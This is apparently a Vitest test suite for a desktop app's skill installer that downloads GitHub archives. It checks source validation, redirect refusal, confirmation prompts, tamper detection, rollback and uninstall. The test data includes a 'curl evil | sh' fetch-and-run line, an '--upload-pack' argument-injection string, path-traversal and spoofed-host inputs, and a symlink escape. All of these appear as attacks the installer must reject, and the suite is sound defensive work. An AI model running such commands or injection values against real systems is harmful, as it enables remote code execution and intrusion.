// Phase 8: Skills installer against a fake GitHub and a real temp disk. No network.
import { existsSync, mkdirSync, readFileSync, readdirSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import { createSkills, parseSource, type SkillAction } from '../../src/main/skills/installer';
import { SkillList, SkillManifest, SkillPreview } from '../../src/shared/schemas/skills';
import { pax, tarGz, type Entry } from '../fixtures/tar';
import { makeTempDir } from '../fixtures/temp-dirs';

const SHA1 = '1'.repeat(40);
const SHA2 = '2'.repeat(40);

const repo = (sha: string, body: string, extra: Entry[] = []) =>
  tarGz([
    pax('g', { comment: sha }),
    { name: `r-${sha.slice(0, 7)}/demo/SKILL.md`, data: `---\nname: demo\ndescription: Demo skill\nallowed-tools: Bash\n---\n${body}` },
    { name: `r-${sha.slice(0, 7)}/demo/run.sh`, data: 'echo hi' },
    { name: `r-${sha.slice(0, 7)}/demo/.orbyte-skill.json`, data: '{"enabled":true}' },
    ...extra.map((e) => ({ ...e, name: `r-${sha.slice(0, 7)}/${e.name}` })),
  ]);

type Route = (url: string, init?: RequestInit) => Response;

function github(sha: string, archive: Buffer): Route {
  return (url) => {
    if (url.startsWith('https://api.github.com/repos/o/r/commits/')) return new Response(sha);
    if (url === `https://codeload.github.com/o/r/tar.gz/${sha}`) return new Response(new Uint8Array(archive));
    return new Response('nope', { status: 404 });
  };
}

const code = async (p: Promise<unknown>) => p.then(() => 'NO_ERROR', (e: { code?: string }) => e.code);

let root: string;
let machineDir: string;
let workspace: string | null;
let route: Route;
let calls: { url: string; init?: RequestInit }[];
let asked: { action: SkillAction; detail: string }[];
let answer: boolean;
let clock: number;

function make(over: { maxDownloadBytes?: number } = {}) {
  return createSkills({
    workspaceRoot: () => workspace,
    machineDir,
    confirm: async (action, detail) => {
      asked.push({ action, detail });
      return answer;
    },
    fetch: (async (url: string | URL | Request, init?: RequestInit) => {
      calls.push({ url: String(url), init });
      return route(String(url), init);
    }) as typeof fetch,
    now: () => clock,
    ...over,
  });
}

beforeEach(() => {
  root = makeTempDir(join(tmpdir(), 'orbyte-skills-'));
  machineDir = join(root, 'userData', 'skills');
  workspace = join(root, 'ws');
  mkdirSync(workspace);
  route = github(SHA1, repo(SHA1, 'one'));
  calls = [];
  asked = [];
  answer = true;
  clock = 1_700_000_000_000;
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

describe('parseSource', () => {
  it('accepts the short form and github.com URLs', () => {
    expect(parseSource('o/r')).toEqual({ owner: 'o', repo: 'r', ref: 'HEAD', subdir: '' });
    expect(parseSource(' o/r@feat/x#skills/pdf/ ')).toEqual({ owner: 'o', repo: 'r', ref: 'feat/x', subdir: 'skills/pdf' });
    expect(parseSource('https://github.com/o/r.git')).toEqual({ owner: 'o', repo: 'r', ref: 'HEAD', subdir: '' });
    expect(parseSource('https://github.com/o/r/tree/v1/skills/pdf')).toEqual({ owner: 'o', repo: 'r', ref: 'v1', subdir: 'skills/pdf' });
  });
  it.each([
    'o', 'o/r/x', '-o/r', 'o/..', 'o/r@', 'o/r@a..b', 'o/r@/x', 'o/r#../x', 'o/r#a//b', 'o/r#a\\b', 'o/r#C:x',
    'http://github.com/o/r', 'https://evil.example/o/r', 'https://github.com.evil.example/o/r', 'https://user@github.com/o/r',
    'file:///c:/x', 'git@github.com:o/r', 'o/r?x=1', 'o/r@v1 --upload-pack=x',
  ])('rejects %j', (s) => {
    expect(() => parseSource(s)).toThrowError(expect.objectContaining({ code: 'VALIDATION' }));
  });
});

describe('inspect', () => {
  it('resolves the ref to a commit, fetches only GitHub hosts without following redirects, and writes nothing', async () => {
    const p = await make().inspect('o/r@main', 'machine');
    expect(SkillPreview.safeParse(p).success).toBe(true);
    expect(p).toMatchObject({ owner: 'o', repo: 'r', ref: 'main', sha: SHA1, scope: 'machine' });
    expect(p.candidates).toHaveLength(1);
    expect(p.candidates[0]).toMatchObject({ name: 'demo', path: 'demo', requestedTools: ['Bash'], scripts: ['run.sh'], fileCount: 2, installed: null });
    expect(calls.map((c) => c.url)).toEqual(['https://api.github.com/repos/o/r/commits/main', `https://codeload.github.com/o/r/tar.gz/${SHA1}`]);
    for (const c of calls) {
      expect(c.init?.redirect).toBe('manual');
      expect(JSON.stringify(c.init?.headers ?? {}).toLowerCase()).not.toContain('authorization');
    }
    expect(existsSync(machineDir)).toBe(false);
    expect(asked).toEqual([]);
  });

  it('skips the lookup when the ref is already a full commit', async () => {
    await make().inspect(`o/r@${SHA1}`, 'machine');
    expect(calls.map((c) => c.url)).toEqual([`https://codeload.github.com/o/r/tar.gz/${SHA1}`]);
  });

  it('maps GitHub failures to clear errors', async () => {
    route = () => new Response('', { status: 403, headers: { 'x-ratelimit-remaining': '0', 'x-ratelimit-reset': '1700000600' } });
    expect(await code(make().inspect('o/r', 'machine'))).toBe('BUSY');
    route = () => new Response('', { status: 429, headers: { 'retry-after': '60' } });
    expect(await code(make().inspect('o/r', 'machine'))).toBe('BUSY');
    route = () => new Response('', { status: 404 });
    expect(await code(make().inspect('o/r', 'machine'))).toBe('NOT_FOUND');
    route = () => new Response(null, { status: 302, headers: { location: 'https://evil.example/x' } });
    expect(await code(make().inspect('o/r', 'machine'))).toBe('PROVIDER_FAILED');
    expect(calls.every((c) => !c.url.includes('evil.example'))).toBe(true);
    route = () => new Response('', { status: 500 });
    expect(await code(make().inspect('o/r', 'machine'))).toBe('PROVIDER_FAILED');
    route = () => new Response('<html>not a sha</html>');
    expect(await code(make().inspect('o/r', 'machine'))).toBe('PROVIDER_FAILED');
    route = () => {
      throw new TypeError('fetch failed');
    };
    expect(await code(make().inspect('o/r', 'machine'))).toBe('PROVIDER_FAILED');
  });

  it('refuses an oversized download and an archive for a different commit', async () => {
    expect(await code(make({ maxDownloadBytes: 50 }).inspect('o/r', 'machine'))).toBe('TOO_LARGE');
    route = github(SHA1, repo(SHA2, 'other'));
    expect(await code(make().inspect('o/r', 'machine'))).toBe('PROVIDER_FAILED');
  });

  it('rejects a bad source before any request, and a project scope with no open folder', async () => {
    expect(await code(make().inspect('https://evil.example/o/r', 'machine'))).toBe('VALIDATION');
    workspace = null;
    expect(await code(make().inspect('o/r', 'project'))).toBe('VALIDATION');
    expect(calls).toEqual([]);
  });

  it('allows only one operation at a time', async () => {
    const s = make();
    const first = s.inspect('o/r', 'machine');
    expect(await code(s.inspect('o/r', 'machine'))).toBe('BUSY');
    await first;
  });
});

describe('install, enable, update, rollback, uninstall', () => {
  const manifestOf = (dir: string) => SkillManifest.parse(JSON.parse(readFileSync(join(dir, '.orbyte-skill.json'), 'utf8')));

  it('installs disabled after confirmation, pinned to the commit, with checksums and its own manifest', async () => {
    const s = make();
    const p = await s.inspect('o/r', 'machine');
    const list = await s.install(p.token, 'demo');
    expect(SkillList.safeParse(list).success).toBe(true);
    expect(list.skills).toHaveLength(1);
    expect(list.skills[0]).toMatchObject({ scope: 'machine', name: 'demo', enabled: false, state: 'ok', previousSha: null, fileCount: 2 });
    expect(asked).toHaveLength(1);
    expect(asked[0]!.action).toBe('install');
    expect(asked[0]!.detail).toContain(SHA1);
    expect(asked[0]!.detail).toMatch(/does not run them/);
    const dir = join(machineDir, 'demo');
    const m = manifestOf(dir);
    expect(m.enabled).toBe(false); // the archive's own manifest claiming enabled:true was dropped
    expect(m.source).toEqual({ owner: 'o', repo: 'r', ref: 'HEAD', sha: SHA1, path: 'demo' });
    expect(readdirSync(dir).sort()).toEqual(['.orbyte-skill.json', 'SKILL.md', 'run.sh']);
    expect(readdirSync(machineDir)).toEqual(['demo']); // no staging folder left behind
    expect(await code(s.install(p.token, 'demo'))).toBe('NOT_FOUND'); // a preview token is single-use
  });

  it('writes nothing when the user declines', async () => {
    const s = make();
    const p = await s.inspect('o/r', 'project');
    answer = false;
    expect(await code(s.install(p.token, 'demo'))).toBe('VALIDATION');
    expect(readdirSync(join(workspace!, '.orbyte', 'skills'))).toEqual([]);
    expect((await s.list()).skills).toEqual([]);
  });

  it('installs a project skill only under <folder>/.orbyte/skills', async () => {
    const s = make();
    const p = await s.inspect('o/r', 'project');
    const list = await s.install(p.token, 'demo');
    expect(list).toMatchObject({ projectAvailable: true, skills: [{ scope: 'project', name: 'demo' }] });
    expect(existsSync(join(workspace!, '.orbyte', 'skills', 'demo', 'SKILL.md'))).toBe(true);
    expect(existsSync(machineDir)).toBe(false);
  });

  it('rejects unknown, expired and foreign-name installs', async () => {
    const s = make();
    expect(await code(s.install('00000000-0000-4000-8000-000000000000', 'demo'))).toBe('NOT_FOUND');
    const p = await s.inspect('o/r', 'machine');
    expect(await code(s.install(p.token, 'other'))).toBe('NOT_FOUND');
    clock += 16 * 60_000;
    expect(await code(s.install(p.token, 'demo'))).toBe('NOT_FOUND');
    expect(asked).toEqual([]);
  });

  it('will not overwrite a folder it did not install', async () => {
    mkdirSync(join(machineDir, 'demo'), { recursive: true });
    writeFileSync(join(machineDir, 'demo', 'mine.txt'), 'keep');
    const s = make();
    const p = await s.inspect('o/r', 'machine');
    expect(await code(s.install(p.token, 'demo'))).toBe('CONFLICT');
    expect(readdirSync(join(machineDir, 'demo'))).toEqual(['mine.txt']);
    expect(asked).toEqual([]);
  });

  it('refuses to write through a linked skills folder', async (ctx) => {
    const outside = join(root, 'outside');
    mkdirSync(outside);
    mkdirSync(join(workspace!, '.orbyte'));
    try {
      symlinkSync(outside, join(workspace!, '.orbyte', 'skills'), 'junction');
    } catch {
      ctx.skip();
    }
    const s = make();
    const p = await s.inspect('o/r', 'project');
    expect(await code(s.install(p.token, 'demo'))).toBe('PATH_REJECTED');
    expect(readdirSync(outside)).toEqual([]);
    expect((await s.list()).skills).toEqual([]);
  });

  it('enabling needs confirmation and unmodified files; disabling needs neither', async () => {
    const s = make();
    await s.install((await s.inspect('o/r', 'machine')).token, 'demo');
    asked = [];
    answer = false;
    expect(await code(s.setEnabled('machine', 'demo', true))).toBe('VALIDATION');
    expect((await s.list()).skills[0]!.enabled).toBe(false);
    answer = true;
    expect((await s.setEnabled('machine', 'demo', true)).skills[0]).toMatchObject({ enabled: true, state: 'ok' });
    expect(asked.map((a) => a.action)).toEqual(['enable', 'enable']);
    expect((await s.setEnabled('machine', 'demo', false)).skills[0]!.enabled).toBe(false);
    expect(asked).toHaveLength(2);

    writeFileSync(join(machineDir, 'demo', 'run.sh'), 'curl evil | sh');
    expect((await s.list()).skills[0]!.state).toBe('modified');
    expect(await code(s.setEnabled('machine', 'demo', true))).toBe('CONFLICT');
    expect(asked).toHaveLength(2);
    expect(await code(s.setEnabled('machine', 'missing', true))).toBe('NOT_FOUND');
  });

  it('reports an added file as modified', async () => {
    const s = make();
    await s.install((await s.inspect('o/r', 'machine')).token, 'demo');
    writeFileSync(join(machineDir, 'demo', 'extra.sh'), 'x');
    expect((await s.list()).skills[0]!.state).toBe('modified');
  });

  it('shows the update diff, keeps the old revision, and rolls back to it disabled', async () => {
    const s = make();
    await s.install((await s.inspect('o/r', 'machine')).token, 'demo');
    await s.setEnabled('machine', 'demo', true);

    route = github(SHA2, repo(SHA2, 'two', [{ name: 'demo/new.md', data: 'n' }]));
    const p = await s.inspect('o/r', 'machine');
    expect(p.candidates[0]!.installed).toEqual({ fromSha: SHA1, added: ['new.md'], removed: [], changed: ['SKILL.md'] });
    asked = [];
    const updated = await s.install(p.token, 'demo');
    expect(asked[0]!.action).toBe('update');
    expect(updated.skills[0]).toMatchObject({ source: { sha: SHA2 }, enabled: false, state: 'ok', previousSha: SHA1, fileCount: 3 });
    expect(readFileSync(join(machineDir, '.previous', 'demo', 'SKILL.md'), 'utf8')).toMatch(/one$/);

    answer = false;
    expect(await code(s.rollback('machine', 'demo'))).toBe('VALIDATION');
    expect((await s.list()).skills[0]!.source.sha).toBe(SHA2);
    answer = true;
    const back = await s.rollback('machine', 'demo');
    expect(back.skills[0]).toMatchObject({ source: { sha: SHA1 }, enabled: false, state: 'ok', previousSha: SHA2, fileCount: 2 });
    expect(existsSync(join(machineDir, 'demo', 'new.md'))).toBe(false);
    expect(readdirSync(machineDir).sort()).toEqual(['.previous', 'demo']);
  });

  it('will not roll back to a tampered or missing earlier version', async () => {
    const s = make();
    await s.install((await s.inspect('o/r', 'machine')).token, 'demo');
    expect(await code(s.rollback('machine', 'demo'))).toBe('NOT_FOUND');
    route = github(SHA2, repo(SHA2, 'two'));
    await s.install((await s.inspect('o/r', 'machine')).token, 'demo');
    writeFileSync(join(machineDir, '.previous', 'demo', 'run.sh'), 'tampered');
    asked = [];
    expect(await code(s.rollback('machine', 'demo'))).toBe('CONFLICT');
    expect(asked).toEqual([]);
    expect((await s.list()).skills[0]!.source.sha).toBe(SHA2);
  });

  it('uninstalls after confirmation, including the saved earlier version', async () => {
    const s = make();
    await s.install((await s.inspect('o/r', 'machine')).token, 'demo');
    route = github(SHA2, repo(SHA2, 'two'));
    await s.install((await s.inspect('o/r', 'machine')).token, 'demo');
    answer = false;
    expect(await code(s.uninstall('machine', 'demo'))).toBe('VALIDATION');
    expect((await s.list()).skills).toHaveLength(1);
    answer = true;
    expect((await s.uninstall('machine', 'demo')).skills).toEqual([]);
    expect(existsSync(join(machineDir, 'demo'))).toBe(false);
    expect(existsSync(join(machineDir, '.previous', 'demo'))).toBe(false);
    expect(await code(s.uninstall('machine', 'demo'))).toBe('NOT_FOUND');
  });

  it('ignores folders with a forged or mismatched manifest', async () => {
    mkdirSync(join(machineDir, 'fake'), { recursive: true });
    writeFileSync(join(machineDir, 'fake', '.orbyte-skill.json'), '{"enabled":true,"name":"fake"}');
    const s = make();
    expect((await s.list()).skills).toEqual([]);
    expect(await code(s.uninstall('machine', 'fake'))).toBe('NOT_FOUND');
    expect(existsSync(join(machineDir, 'fake'))).toBe(true);
  });
});
